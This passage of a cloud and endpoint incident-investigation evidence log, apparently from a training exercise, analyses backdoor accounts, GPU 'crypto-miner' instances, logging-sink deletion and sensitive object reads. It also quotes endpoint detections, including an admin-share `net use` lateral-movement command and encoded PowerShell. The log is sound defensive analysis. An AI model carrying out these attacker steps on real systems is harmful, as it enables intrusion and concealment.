- **Firewall assessment:** The request explicitly specified unrestricted IPv4 ingress across all protocols. This supports serious network-exposure concern, not proof of actual internet reachability or attacker use.
- **Firewall limitations:** Network/instance attachment, public addressing, routing, host controls, actual connections, and current firewall state remain unknown. No linkage to either GPU instance was returned.
- **Instance requests:** `gcp-insert-0005` and `gcp-insert-0006` requested `crypto-miner-01` and `crypto-miner-02` in `us-central1-a`, using machine type `a2-highgpu-8g` and an Ubuntu 22.04 LTS boot image.
- **Instance authorization and responses:** Both recorded `compute.instances.create` as granted and returned `targetLink` values referencing the respective instance resources. This supports processed insert operations with returned resource metadata.
- **Compute-abuse assessment:** GPU-oriented machine types, the instance names, and the broader incident context make unauthorized compute-resource abuse—potentially cryptomining—a strong investigative concern.
- **Compute limitations:** Instance boot/running state, installed software, cryptomining execution, pool connections, incurred costs, and current existence remain unknown. No startup script or workload telemetry was returned.
- **Provisional GCP sequence:** GCP `Timestamp` places the firewall insert at 2:03:30 PM, `crypto-miner-01` at 2:04:15 PM, and `crypto-miner-02` at 2:04:45 PM. This supports a GCP-only display sequence, not attachment or causation between the resources.
- **Cross-cloud comparison:** Similar backdoor identities, persistent credentials, broad privileges, broad ingress, GPU compute, and logging-related changes across AWS and GCP strengthen the assessment of a coordinated multi-cloud intrusion pattern. They do not prove identical outcomes or one human operator.
- **Outcome limitations:** Authorization `granted = true` was not used alone as proof of completion. Response resource links do not establish current state, reachability, or workload execution.
- **Timestamp limitation:** `TimeGenerated = Dec 5, 2026 7:19:18 PM` remains separate from the varying Oct 2 GCP `Timestamp` values.
- **Exfiltration assessment:** Unchanged. These events do not establish successful object reads, transfer outside GCP, or endpoint-to-C2 content.
- **Response considerations for later reporting:** Preserve evidence and recommend authorized validation of the firewall's network/application context, both instances and workloads, associated costs, and current state. No GCP resources were accessed or changed during this investigation.
- **Next step:** Inspect the three GCP storage list/read records for request, response, and outcome details.
- **Screenshot:** `evidence/screenshots/P2-E19-gcp-firewall-compute-details.png`.

### P2-E20 — GCP bucket discovery and authorized object-read activity (Q36)

- **Evidence source:** Four Cloud Storage audit records from the previously identified GCP `mirage` matches.
- **Principal:** All four records identified `mirage@pkwork.onmicrosoft.com` in both top-level and nested principal fields.
- **Bucket listing (`gcp-insert-0007`):** `storage.objects.list` targeted bucket `pocaas-confidential-data`. Authorization information recorded `storage.objects.list` as granted, and `NumResponseItems = 42`. Response was `{}`.
- **Bucket-list interpretation:** The record supports storage discovery and a list operation associated with 42 response items. It does not establish that 42 objects were downloaded, exfiltrated, sensitive, or transferred outside GCP.
- **List-content limitation:** The response did not enumerate the 42 items, so their identities, composition, and sensitivity remain unknown.
- **Object-read activity:** Three `storage.objects.get` records targeted `financial-report-2026.xlsx`, `employee-pii-export.csv`, and `api-keys-production.json` in `pocaas-confidential-data`.
- **Authorization:** Each object-read record included an exact object-level request and recorded `storage.objects.get` as granted on the corresponding resource.
- **Response limitation:** All three object-read responses were `{}`. No object-content metadata, byte count, hash, complete-download confirmation, or destination was returned.
- **Outcome assessment:** The records support authorized object-read activity attributed to `mirage`, but complete content retrieval and subsequent transfer outside GCP remain unconfirmed. Authorization `granted = true` was not treated as proof of completed retrieval or exfiltration.
- **Potential sensitivity:** Object names suggest financial information, employee PII, and production API secrets. Their actual contents and sensitivity have not been validated.
- **Homework assessment:** Successful exfiltration remains unestablished, and what was exfiltrated remains unknown. The three objects are targets of read events, not confirmed exfiltrated files.
- **Cross-source limitation:** The GCP objects must not be conflated with the AWS S3 objects or assumed to have been included in the approximately 183 MB of endpoint-to-C2 traffic.
- **Provisional GCP sequence:** GCP `Timestamp` places bucket listing at 2:05:30 PM, the first two object reads at 2:06:10 PM and 2:06:35 PM, and the API-keys read at 2:11:45 PM. This is a GCP-only sequence and does not establish concealment or cross-cloud causation.
- **Response considerations for later reporting:** Preserve evidence and recommend authorized validation of object-access outcomes, object sensitivity, available storage telemetry, and any credential exposure. Do not access or download the referenced objects as part of this investigation.
- **Next step:** Inspect the GCP `DeleteSink` and `UpdateSink` records to determine which logging exports were targeted and what changes were requested or returned.
- **Screenshot:** `evidence/screenshots/P2-E20-gcp-storage-access-details.png`.

### P2-E21 — GCP logging-sink deletion and disablement requests (corrected Q37)

- **Query correction:** The original Q37 filter `MethodName has "Sink"` returned no rows because `has` is term-based rather than a general substring operator. The corrected query used the two exact method names observed in Q32 and returned both records.
- **DeleteSink (`gcp-insert-0010`):** At GCP `Timestamp = Oct 2, 2026 2:07:50 PM`, a request targeted `projects/pocaas-prod-01/sinks/export-all-logs`. Authorization information recorded `logging.sinks.delete` as granted on that sink. Response was `{}`.
- **DeleteSink assessment:** The deletion request is confirmed as audit telemetry. Successful deletion and current sink state remain unconfirmed.
- **DeleteSink limitations:** The record does not establish deletion of existing exported logs, erasure of original Cloud Logging entries, or cessation of all logging. A sink-deletion operation concerns log routing/export rather than inherently deleting stored evidence.
- **UpdateSink (`gcp-insert-0011`):** At GCP `Timestamp = Oct 2, 2026 2:08:30 PM`, authorization information recorded `logging.sinks.update` as granted on `projects/pocaas-prod-01/sinks/_Default`. The request specified sink `_Default` with `disabled = true`. Response was `{}`.
- **UpdateSink assessment:** The disablement request is confirmed as audit telemetry. Successful application, current state, affected log categories/destinations, and operational impact remain unconfirmed.
- **Outcome limitation:** `granted = true` records an authorization decision. Neither empty response was treated as independent proof of success or failure.
- **Provisional GCP sequence:** GCP `Timestamp` places the two sink requests after the financial and employee-PII object-read events and before the API-keys object-read and TokenCreator-policy events. This supports concern about logging-export interference during the suspicious sequence, not proof of concealment or log loss.
- **Evidence-survival observation:** The later API-keys object-read record remains present in the reviewed logs; its presence must not be used to infer whether the sink requests succeeded.
- **Multi-platform assessment:** AWS logging-stop/trail-delete requests, GCP sink-delete/disable requests, and endpoint monitoring-tampering commands collectively support concern about interference with security visibility. Platform-wide logging disablement and evidence destruction are not established.
- **Exfiltration assessment:** Unchanged. These sink records do not establish successful object retrieval, transmitted content, or transfer outside GCP.
- **Response considerations for later reporting:** Preserve available evidence and recommend authorized validation of both sinks, their current configuration, export continuity, and possible visibility gaps. No logging configurations were changed during this investigation.
- **Next step:** Review the project/time window more broadly because Q32 covered only records containing `mirage`, while insert IDs skipped from 0011 to 0024.
- **Screenshot:** `evidence/screenshots/P2-E21-gcp-logging-sink-requests.png`.

### P2-E22 — GCP project-record completeness check (Q39)

- **Q38 limitation:** The custom `datetime(...)` window returned no rows despite known project activity. It was treated as an unsuccessful timestamp-literal filter, not evidence of absent activity.
- **Q39 observed result:** Project `pocaas-prod-01` contained 25 visible records under the current portal scope.
- **Timestamp ranges:** GCP `Timestamp` ranged from Oct 2, 2026 2:00:05 PM to Oct 2, 2026 2:12:00 PM. Both minimum and maximum `TimeGenerated` were Dec 5, 2026 7:19:18 PM.
- **Completeness finding:** Q32 returned 13 records containing `mirage`, leaving 12 additional project records requiring review. These additional records are not automatically malicious or incident-related.
- **Timestamp limitation:** `Timestamp` and `TimeGenerated` remain separate fields with different displayed dates and semantics.
- **Next step:** Review all 25 project records without a custom datetime filter, then distinguish the 13 previously reviewed records from genuinely new activity.
- **Screenshot:** `evidence/screenshots/P2-E22-gcp-project-record-count.png`.

### P2-E23 — Expanded GCP project review and newly identified activity (Q40)

- **Observed result:** Q40 returned all 25 visible records for project `pocaas-prod-01`: the 13 previously reviewed records plus 12 additional records with insert IDs `gcp-insert-0012` through `gcp-insert-0023`.
- **Deduplication:** The original 13 records were not counted again. The additional records include contextual read/deployment activity as well as security-relevant events.
- **Backdoor-account activity:** At GCP `Timestamp = Oct 2, 2026 2:10:00 PM`, `gcp-insert-0022` recorded `v1.compute.instances.insert` targeting `crypto-miner-03`, with principal `backdoor-svc-gcp@pocaas-prod-01.iam.gserviceaccount.com`.
- **Assessment:** This is the first reviewed operation attributed directly to the backdoor service account itself. In the provisional GCP timestamp sequence, it follows the service-account creation, key-metadata response, and returned project Owner binding. It strengthens concern about subsequent abuse of that identity for additional compute infrastructure.
- **Backdoor-event limitations:** Q40 does not establish which credential or authentication mechanism was used, whether key `abc123def456` was used, whether instance creation/start succeeded, or whether cryptomining occurred. Detailed authentication, request, response, and source fields are required.
- **Denied external attempts:** `gcp-insert-0020` and `gcp-insert-0021` recorded `CreateServiceAccount` and `SetIamPolicy` attempts by `eve.hacker@external-domain.com`, both with `StatusMessage = Permission denied`.
- **Denied-attempt interpretation:** These are denied security-sensitive attempts, not successful compromise, persistence, or privilege escalation. Their relationship to `mirage`, `backdoor-svc-gcp`, and the later instance-insert event remains unknown.
- **Deployment activity:** Four records attributed to `deploy-pipeline` involved listing application-log objects, creating a deployment artifact, and stopping/starting `web-frontend-01`. These may be routine deployment activity; maliciousness and operation outcomes were not established.
- **TokenCreator timing caution:** The deployment operations occurred before the later request to grant `mirage` TokenCreator access on `deploy-pipeline`. They must not be attributed to that later policy request.
- **Other principals:** Jane Smith performed instance get/list operations, and Bob Jones performed IAM/service-account/instance read operations. Neither is confirmed compromised, targeted, or involved in the attack.
- **Scope update:** Prioritize detailed review of `gcp-insert-0022`, then inspect the two denied external attempts. Retain deployment activity as contextual scope requiring validation rather than confirmed malicious activity.
- **Timeline limitation:** This remains a GCP-only sequence using `Timestamp`; all records still share the same December 5 `TimeGenerated` value.
- **Completeness limitation:** The review covers the 25 records visible under the current portal scope, not necessarily every historical GCP event for the project.
- **Exfiltration assessment:** Unchanged. None of the additional records establishes successful object retrieval, transfer outside GCP, or endpoint-to-C2 content.
- **Next step:** Inspect authentication, authorization, source, request, response, and status details for the backdoor instance-insert and two denied external attempts.
- **Screenshot:** `evidence/screenshots/P2-E23-gcp-full-project-activity.png`.

### P2-E24 — GCP backdoor-account instance request and denied external attempts (Q41)

- **Backdoor instance request (`gcp-insert-0022`):** At GCP `Timestamp = Oct 2, 2026 2:10:00 PM`, `v1.compute.instances.insert` targeted `crypto-miner-03` with machine type `a2-highgpu-8g`. Principal and nested authentication email were both `backdoor-svc-gcp@pocaas-prod-01.iam.gserviceaccount.com`.
- **Authorization and source:** Authorization recorded `compute.instances.create` as granted on the target resource. Caller IP was `198.51.100.42`, and caller-supplied user agent was `google-cloud-sdk gcloud/450.0.0`.
- **Outcome limitation:** Response was `{}`, with no `targetLink`, instance metadata, explicit success response, or error. The authorized insert request is supported, but successful creation, boot/running state, and workload remain unknown. `granted = true` was not treated as proof of creation.
- **Authentication limitation:** The record does not establish that key `abc123def456`, service-account impersonation, or any particular credential authenticated the operation. The human operator remains unknown.
- **Infrastructure correlation:** Caller IP `198.51.100.42` matches the earlier GCP `mirage` activity and reviewed AWS records. This supports a possible relationship between earlier identity abuse and subsequent backdoor-account activity, but not common ownership, device, operator, or credential use.
- **Client limitation:** The Google Cloud SDK user agent is caller-supplied context, not proof of a particular workstation or execution environment.
- **Denied CreateServiceAccount (`gcp-insert-0020`):** At 2:09:00 PM, `eve.hacker@external-domain.com` requested account ID `evil-svc`. Authorization recorded `iam.serviceAccounts.create` as not granted. Status code was 7 with `Permission denied`, and severity was `WARNING`.
- **Denied SetIamPolicy (`gcp-insert-0021`):** At 2:09:15 PM, the same external principal attempted project-level `SetIamPolicy`. Authorization recorded `resourcemanager.projects.setIamPolicy` as not granted. Status code was 7 with `Permission denied`, and severity was `WARNING`. No requested policy or role was displayed.
- **Denied-event source:** Both external attempts used caller IP `91.219.236.100` and caller-supplied user agent `python-requests/2.31.0`.
- **Denied-attempt assessment:** The evidence supports denied security-sensitive requests, not creation of `evil-svc`, successful IAM modification, or compromise of the project or external account.
- **Relationship limitation:** The denied attempts and backdoor instance request differed in principal, caller IP, and user agent. Their close GCP timestamps do not establish a causal or operational relationship. They remain separate investigative threads.
- **Compute assessment:** `crypto-miner-01` and `crypto-miner-02` had returned resource links, while `crypto-miner-03` had an authorized request but empty response. Unauthorized compute abuse remains a strong concern, potentially cryptomining, but actual cryptomining is unproven.
- **Exfiltration assessment:** Unchanged. These records do not establish object retrieval, transfer outside GCP, or endpoint-to-C2 content.
- **Response considerations for later reporting:** Preserve evidence and recommend authorized validation of the backdoor account's authentication/use, `crypto-miner-03` outcome, and the denied external attempts. No GCP resources were accessed or changed during this investigation.
- **Next step:** Review the visible AWS dataset for additional records that the `mirage`-only search may have missed, following the GCP completeness-check lesson.
- **Screenshot:** `evidence/screenshots/P2-E24-gcp-backdoor-and-denied-attempts.png`.

### P2-E25 — AWS record-completeness check (Q42)

- **Observed result:** The current portal scope contained 47 visible `AWSCloudTrail` records.
- **Mirage-user records:** 25 records had `UserIdentityUserName == "mirage"`, matching the 25 AWS records already reviewed.
- **Additional records:** 22 visible records had other, blank, or differently represented username values and require review. They are not automatically malicious or incident-related.
- **Username diversity:** `dcount(UserIdentityUserName)` returned an estimated six distinct username values. The identities and human/service classifications remain unexamined.
- **Timestamp range:** All 47 records displayed the same `TimeGenerated`: Dec 5, 2026 7:17:32 PM. This field cannot reconstruct AWS event order.
- **Completeness limitation:** The review covers records visible under the current portal scope, not necessarily all historical AWS activity.
- **Next step:** Review all 47 visible AWS records by event ID, operation, principal, access-key identifier, source, region, and error fields, then isolate the 22 records not previously examined.
- **Screenshot:** `evidence/screenshots/P2-E25-aws-record-completeness.png`.

### P2-E26 — Expanded AWS review and backdoor-identity activity (Q43)

- **Observed result:** Q43 returned all 47 visible AWS records: 25 previously reviewed `mirage` records and 22 additional records involving five other usernames.
- **Identity distribution:** `mirage` 25, `jane.smith` 6, `deploy-svc` 6, `bob.jones` 5, `backdoor-svc` 3, and `eve.hacker` 2. These six visible username values were consistent with Q42's estimated distinct count.
- **Backdoor-svc activity:** Three records were attributed to `backdoor-svc`: two `ConsoleLogin` records and one `DescribeInstances` record. All displayed access-key ID `AKIAI99ATTACKKEY` and region `eu-west-1`.
- **Backdoor sources:** One console-login record and the DescribeInstances record used source `203.0.113.77`; the other console-login record used `198.51.100.42`.
- **Backdoor assessment:** The records expand the evidence from backdoor identity/credential creation to separate events attributed directly to that identity. Successful console authentication, human operator, device count, and any infrastructure changes remain unestablished.
- **Backdoor outcome limitation:** ConsoleLogin names and blank error fields were not treated as proof of successful authentication. DescribeInstances is a read/discovery operation. The shared access-key identifier does not establish the console authentication mechanism.
- **Correlation limitation:** `203.0.113.77` also appeared as a small allowed Q16 destination, and `198.51.100.42` recurred across other suspicious sources. These are correlation points, not proof of common ownership, operator, device, or causation.
- **Failed AWS authentication:** Two `ConsoleLogin` records for `eve.hacker`, event IDs ending 0034 and 0035, displayed `Failed authentication`. Both used source `91.219.236.100` and region `us-east-1`.
- **Cross-cloud correlation:** The same source IP appeared in the denied GCP attempts involving `eve.hacker@external-domain.com`. This does not establish a common human identity, account compromise, or causal relationship with backdoor activity.
- **Deploy-svc activity:** Six records included `AssumeRole`, `DescribeInstances`, `GetObject`, two `PutObject` operations, and `TerminateInstances`, all from `10.0.5.100` in `us-east-1`. Target roles, objects, instances, outcomes, and expected automation context require validation.
- **Other principals:** Jane Smith and Bob Jones records consisted of console-login and read-oriented administrative operations. Neither principal is confirmed compromised, targeted, malicious, or benign based solely on Q43.
- **Deduplication:** The original 25 records were not counted again. Rows with blank AwsEventId values were preserved without inventing identifiers.
- **Timeline limitation:** All 47 records share the same displayed `TimeGenerated`; event IDs and display order do not establish chronology.
- **Completeness limitation:** Q43 covers records visible under the current portal scope, not necessarily all historical AWS activity.
- **Exfiltration assessment:** Unchanged. Q43 supplies no evidence of object content, successful transfer outside AWS, or endpoint-to-C2 content.
- **Next steps:** Inspect detailed authentication/outcome fields for the three backdoor-svc records and two failed eve.hacker logins; then review deploy-svc role, object, and instance-termination details.
- **Screenshot:** `evidence/screenshots/P2-E26-aws-expanded-activity.png`.

### P2-E27 — Successful AWS backdoor console access and failed external logins (Q44)

- **Backdoor console-login outcomes:** Two `ConsoleLogin` records attributed to `backdoor-svc` contained `ResponseElements = {"ConsoleLogin":"Success"}`. Both also recorded `MFAUsed = No` and `SessionMfaAuthenticated = false`.
- **Backdoor principal:** Both identified ARN `arn:aws:iam::123456789012:user/backdoor-svc`, account `123456789012`, access-key ID `AKIAI99ATTACKKEY`, region `eu-west-1`, and the AWS eu-west-1 console URL.
- **Backdoor login sources:** Event `a1b2c3d4-0030-4000-8000-000000000030` used source `198.51.100.42` with a Windows NT 10.0 browser user agent. A second record with blank AwsEventId used source `203.0.113.77` with an X11/Linux browser user agent.
- **Backdoor access assessment:** The explicit success responses strongly support successful AWS console authentication attributed to the backdoor identity. This is evidence of actual backdoor-account access, not merely creation of unused credentials.
- **MFA finding:** No MFA was recorded as used for either successful backdoor console login. Whether MFA was configured, required, disabled, or bypassed remains unknown.
- **Source/device limitation:** Two successful login records do not prove two people, devices, or compromises. IPs, regions, and caller-supplied user agents do not establish physical location or device identity.
- **DescribeInstances request:** A separate record attributed to `backdoor-svc` used source `203.0.113.77`, region `eu-west-1`, access-key ID `AKIAI99ATTACKKEY`, and an AWS CLI describe-instances user agent. It supports an EC2 discovery API request.
- **Discovery limitations:** No response or error details were displayed. Returned instance information, request success, and subsequent infrastructure modification remain unknown. DescribeInstances does not itself create, modify, or terminate instances.
- **Privilege limitation:** The backdoor API activity does not prove that the earlier AdministratorAccess attachment request succeeded or that the requester had administrative privileges.
- **Credential limitation:** The shared access-key ID is consistent with the previously identified backdoor credential artifact but does not prove the secret key or human operator used, and does not establish the console authentication mechanism.
- **Eve.hacker failures:** Event IDs ending 0034 and 0035 contained `ConsoleLogin = Failure`, `ErrorMessage = Failed authentication`, `MFAUsed = No`, and `SessionMfaAuthenticated = false`. Both used source `91.219.236.100`, region `us-east-1`, and an X11/Linux browser user agent.
- **Failed-login assessment:** These are two distinct failed-authentication records, not successful access or confirmed compromise. MFA fields on failed logins do not reveal what would have been required after successful password authentication.
- **Cross-cloud correlation:** Source `91.219.236.100` also appeared in denied GCP attempts. This remains a correlation point, not proof of a common operator or connection to backdoor-svc.
- **Chronology limitation:** All five records share `TimeGenerated = Dec 5, 2026 7:17:32 PM`. Their order relative to backdoor creation, each other, and other AWS operations cannot be established from timestamps or event IDs.
- **Exfiltration assessment:** Unchanged. These events do not establish data access, successful object transfer, or endpoint-to-C2 content.
- **Next step:** Inspect the six deploy-svc operations to identify targeted roles, objects, and instances and assess expected automation versus suspicious activity.
- **Screenshot:** `evidence/screenshots/P2-E27-aws-backdoor-login-and-failed-auth.png`.

### P2-E28 — AWS deployment-like activity and unresolved termination outcome (Q45)

- **Evidence source:** Six records attributed to IAM user `deploy-svc`.
- **Common context:** All identified principal ARN `arn:aws:iam::123456789012:user/deploy-svc`, source `10.0.5.100`, region `us-east-1`, access-key ID `AKIAI55DEPLOYEXAMPLE`, `SessionMfaAuthenticated = false`, and Java AWS SDK user agent `aws-sdk-java/2.20.0`.
- **AssumeRole:** Request targeted `arn:aws:iam::123456789012:role/DeployRole` with session name `deploy-session-001`. Response returned temporary access-key ID `ASIAJEXAMPLETEMP01` and expiration `10/02/2026 12:20:45`.
- **AssumeRole assessment:** Returned credential metadata supports an STS role-assumption response. It does not establish subsequent temporary-credential use, organizational authorization, or DeployRole permissions. No secret key or session token appeared in the supplied output.
- **Authentication limitation:** The other five records identified base IAM user `deploy-svc`, not the assumed role session. Tied timestamps prevent placing AssumeRole before or after them.
- **DescribeInstances:** Request was `{}`, with no response displayed. Returned instance information and outcome remain unknown.
- **S3 read:** `GetObject` targeted `deploy-artifacts-prod/config/app-settings.json`. Retrieval success and content remain unknown.
- **S3 writes:** Two `PutObject` requests targeted `releases/v2.4.1/app.zip` and `releases/v2.4.1/checksum.md5` in `deploy-artifacts-prod`. Write success, artifact integrity, and authorization remain unknown.
- **Deployment interpretation:** Configuration access, versioned release uploads, instance discovery, and instance termination form a deployment-like workflow. This is a plausible hypothesis, not proof of routine or authorized automation.
- **Alternative hypothesis:** Compromise or abuse of deployment credentials/automation remains open. Artifact tampering, configuration exposure, and unauthorized role use were not established.
- **TerminateInstances:** Request targeted `i-0oldinstance0001`. No state-change response was displayed. Successful termination, instance purpose, and whether this was expected cleanup or disruptive activity remain unknown.
- **Exfiltration limitation:** PutObject writes data into S3 and does not establish exfiltration. The deployment GetObject is separate from the sensitive-looking objects targeted by `mirage`; no data transfer outside AWS was established.
- **Correlation limitation:** No direct evidence links deploy-svc to mirage, backdoor-svc, or the suspicious endpoint activity. It remains a separate validation thread.
- **Chronology limitation:** All six records share the same TimeGenerated. The AssumeRole expiration string was preserved as displayed and not merged into the incident timeline.
- **Scope for validation:** deploy-svc, DeployRole, temporary access-key ID ASIAJEXAMPLETEMP01, bucket deploy-artifacts-prod, the three object keys, and instance i-0oldinstance0001 require authorized contextual review.
- **Next step:** Inspect Jane Smith and Bob Jones records for authentication outcomes and operational context, without presuming their accounts were compromised.
- **Screenshot:** `evidence/screenshots/P2-E28-aws-deploy-svc-details.png`.

### P2-E29 — AWS contextual administrative activity for Bob Jones and Jane Smith (Q46)

- **Coverage:** Q46 returned all 11 remaining visible AWS records: five for `bob.jones` and six for `jane.smith`.
- **Console authentication:** Both users had `ConsoleLogin = Success`, `MFAUsed = Yes`, and `SessionMfaAuthenticated = true`. Bob used source `203.0.113.50`; Jane used source `198.51.100.22`. Both displayed Macintosh browser user agents.
- **Authentication limitation:** MFA-protected successful authentication supports the recorded login outcome but does not prove which human authenticated, that the accounts were not compromised, or that subsequent activity was authorized.
- **Bob Jones activity:** Four read-oriented operations were recorded: DescribeInstanceStatus, DescribeSecurityGroups, GetBucketAcl, and GetBucketLogging. The latter two targeted bucket `corp-data-prod`.
- **Bob source context:** These operations used source `203.0.113.50`, AWS CLI user agent, and `SessionMfaAuthenticated = true`. No response or error details were displayed.
- **Bucket-read distinction:** GetBucketAcl and GetBucketLogging request configuration metadata, not object contents. They do not establish access to the three sensitive-looking S3 objects or exfiltration.
- **Bob assessment:** The records may represent administrative review of a bucket already in incident scope, but discovery using valid credentials remains an alternative. Bob is contextually relevant, not confirmed compromised, targeted, or malicious.
- **Jane Smith activity:** Five administrative operations were recorded: DescribeAlarms, DescribeInstances, DescribeTrails, ListBuckets, and ListUsers.
- **Jane source context:** These operations used source `198.51.100.22`, AWS CLI user agent, and `SessionMfaAuthenticated = true`.
- **ListBuckets response:** Returned metadata included bucket `corp-data-prod`. Other operations displayed no responses or errors.
- **Jane assessment:** The activity could represent cloud administration, auditing, or incident review. It does not establish object access, infrastructure modification, or malicious discovery.
- **Scope conclusion:** Bob and Jane remain contextual identities unless additional evidence changes their status. Their presence in the dataset alone does not make them affected accounts.
- **Visible AWS coverage:** With Q46, all 47 visible AWS records have received at least an overview review, with deeper inspection of security-sensitive operations. This does not establish completeness beyond the current portal scope.
- **Chronology limitation:** All records retain the same TimeGenerated; their ordering and relationships to mirage/backdoor-svc activity remain unknown.
- **Exfiltration assessment:** Unchanged. Q46 contains bucket configuration/listing metadata only and no evidence of sensitive-object transfer outside AWS.
- **Next step:** Perform an Okta completeness review to determine whether the six mirage matches omitted other relevant identity events, including activity affecting Priya Sharma, the CEO account, or other principals.
- **Screenshot:** `evidence/screenshots/P2-E29-aws-contextual-admin-activity.png`.

### P2-E30 — Full Okta dataset review and other-account scope (Q47)

- **Observed result:** Q47 returned all 36 visible Okta records: the six previously reviewed `mirage` records and 30 additional records involving `psharma`, `ceo`, `aturner`, `spatel`, and `jliu`.
- **Actor distribution:** `mirage` 6, `psharma` 13, `ceo` 6, `aturner` 5, `spatel` 4, and `jliu` 2.
- **Additional event types:** The 30 additional records consisted of seven OAuth token grants, nine sign-on-policy evaluations, ten authentication-via-MFA events, and four `psharma` session starts. No additional privilege-grant, API-token-creation, or MFA-administration events were identified.
- **Priya Sharma sessions:** Four session-start records were present. Two used `OKTA_VERIFY_PUSH` and targeted AWS Console and Okta Dashboard; two used `PASSWORD` and targeted Microsoft 365 and AWS Console. All displayed US source locations.
- **Priya Sharma MFA activity:** Five separate `user.authentication.auth_via_mfa` records were present, all with US source locations.
- **Priya Sharma assessment:** Password and Okta Verify Push sessions were recorded, but attacker control, MFA bypass, account takeover, and any causal connection to the `mirage` MFA-factor deactivation remain unestablished.
- **CEO activity:** The account had three OAuth token-grant and three sign-on-policy evaluation records. No session-start or authentication-via-MFA record appeared in the visible dataset.
- **CEO assessment:** The account was targeted by the previously reviewed MFA reset-all event, but subsequent attacker login or takeover is not established. OAuth token grants and policy evaluations are not equivalent to interactive account takeover.
- **Other accounts:** `aturner`, `spatel`, and `jliu` had contextual OAuth, policy, and MFA-authentication activity. None was a target in the reviewed `mirage` administrative events, and Q47 does not establish their compromise.
- **Mirage MFA assessment:** The only visible Mirage session-start record used `PASSWORD`, and no `user.authentication.auth_via_mfa` record for Mirage appeared in the 36 visible records. MFA requirement, challenge, validation, bypass, and trusted-session context remain unknown.
- **Other-account homework finding:** Recorded `mirage` administrative activity directly targeted `psharma` and `ceo` through MFA-related events. Their investigation scope is confirmed, but successful attacker sessions or account takeover are not.
- **Timestamp limitation:** All 36 records share `TimeGenerated = Dec 5, 2026 7:15:52 PM`. No before/after relationship between MFA administration, sessions, token grants, or other events can be established.
- **Location/device limitation:** Varied cities and operating systems cannot support impossible-travel, attacker-count, or device-compromise conclusions under the tied-timestamp conditions.
- **Completeness limitation:** Findings apply to the 36 records visible under the current portal scope, not necessarily all historical Okta activity.
- **Exfiltration assessment:** Unchanged. Q47 provides no evidence about cloud-object retrieval, transfer outside cloud platforms, or endpoint-to-C2 content.
- **Next step:** Search other scoped evidence sources for `psharma` and `ceo` to determine whether non-Okta telemetry supports access to or abuse of those targeted accounts.
- **Screenshot:** `evidence/screenshots/P2-E30-okta-full-dataset.png`.

### P2-E31 — Cross-source evidence map for `psharma` (Q48)

- **Duplicate handling:** The student supplied the same Q48 output twice. It was recorded and analyzed only once.
- **Observed result:** Five source-table summaries were returned.

| Source table              | Matching records |
| ------------------------- | ---------------: |
| `OktaV2_CL`               |               14 |
| `SecurityAlert`           |                5 |
| `CrowdStrikeDetections`   |                3 |
| `SEG_MailGuard_CL`        |                1 |
| `MailGuard365_Threats_CL` |                1 |

- **Arithmetic total:** 24 source-table matches. This is not a count of unique events because sources may overlap and individual records may contain multiple searched identities.
- **Okta reconciliation:** The 14 matches are consistent with 13 records where `psharma` was the actor and one record where the account was the target of the `mirage`-attributed MFA-factor deactivation. Q48 did not establish an additional Okta event.
- **New review requirement:** Five SecurityAlert records and three CrowdStrikeDetections records containing `psharma` require detailed inspection for host, identity context, behavior, outcome, disposition, and source overlap.
- **Compromise limitation:** These counts do not establish account takeover, malicious endpoint execution, successful attacker actions, or five separate incidents.
- **Email limitation:** One match appeared in each email table. These may be overlapping representations of the previously observed held malicious message and must not be described as two unique emails without validation.
- **Absent-table limitation:** No rows appeared for CommonSecurityLog, AWSCloudTrail, or GCPAuditLogs. This only establishes no literal `psharma` matches under the current search and portal scope, not absence of all related activity.
- **Scope assessment:** Priya Sharma remains directly in scope as the target of an MFA-related event. The new alert and endpoint records require review before her account or any workstation can be classified as compromised.
- **Exfiltration assessment:** Unchanged; Q48 supplies no evidence of transferred content or completed exfiltration.
- **Next steps:** Complete the equivalent scoped source check for `ceo`, then inspect the newly identified `psharma` alert and endpoint records.
- **Screenshot:** `evidence/screenshots/P2-E31-psharma-source-map.png`.

### P2-E32 — Cross-source evidence map for `ceo` (Q49)

- **Duplicate handling:** The student supplied the same Q49 output twice. It was recorded and analyzed only once.
- **Observed result:** Five source-table summaries were returned.

| Source table              | Matching records |
| ------------------------- | ---------------: |
| `OktaV2_CL`               |                7 |
| `SecurityAlert`           |                6 |
| `CrowdStrikeDetections`   |                3 |
| `MailGuard365_Threats_CL` |                2 |
| `SEG_MailGuard_CL`        |                1 |

- **Arithmetic total:** 19 record matches, not 19 unique events. Source overlap and multi-identity records may contribute to the totals.
- **Okta reconciliation:** Seven matches are consistent with six records where `ceo` was the actor in Q47 and one `mirage`-attributed MFA reset-all event targeting the account. No additional CEO login or takeover was established.
- **New review requirement:** Six SecurityAlert records, three CrowdStrikeDetections records, and three email-security matches require detailed context inspection.
- **Identity-context limitation:** It is not yet known whether `ceo` appears as actor, target, sender, recipient, display name, or incidental text in those records.
- **Alert/endpoint limitations:** Hostnames, behaviors, outcomes, dispositions, and overlap between alerts and detections remain unknown. The counts do not prove six incidents, three successful actions, or CEO-account/workstation compromise.
- **Email limitation:** The three email-security matches may represent overlapping records, multiple messages, or unrelated references and require validation before counting unique messages.
- **Absent-table limitation:** No rows appeared for CommonSecurityLog, AWSCloudTrail, or GCPAuditLogs. This only establishes no literal `ceo` matches under the current query conditions.
- **Scope assessment:** The CEO account is directly in scope as the target of an MFA reset-all event, with additional alert, endpoint, and email evidence requiring review. Account takeover remains unconfirmed.
- **Exfiltration assessment:** Unchanged; Q49 provides no evidence of transferred content or completed exfiltration.
- **Next step:** Inspect the three CrowdStrike records for `psharma` and three for `ceo` to establish host, behavior, command, outcome, and disposition context.
- **Screenshot:** `evidence/screenshots/P2-E32-ceo-source-map.png`.

### P2-E33 — Endpoint detections associated with `ceo` and `psharma` (Q50)

- **Observed result:** Six distinct CrowdStrike detection records: three associated with `ceo` on `win11b` / `10.0.1.51` and three associated with `psharma` on `win11d` / `10.0.1.54`.
- **Deduplication:** The records had distinct behavior/detection identifiers, and no returned row contained both identities. They must not automatically be added to SecurityAlert counts as separate incidents.

| Displayed FirstBehavior — Jun 2, 2026 | User/host            | Detection                                                         | Status/action                        |
| ------------------------------------- | -------------------- | ----------------------------------------------------------------- | ------------------------------------ |
| 8:02:24 PM                            | `ceo` / `win11b`     | T1005 document collection using `xcopy` to `C:\Temp\staging`      | `new`; Blocked and Killed            |
| 8:07:12 PM                            | `psharma` / `win11d` | T1021 `net use \\target\C$ /user:admin`                           | `false_positive`; Blocked and Killed |
| 8:12:00 PM                            | `psharma` / `win11d` | T1059 encoded PowerShell                                          | `false_positive`; Not Actioned       |
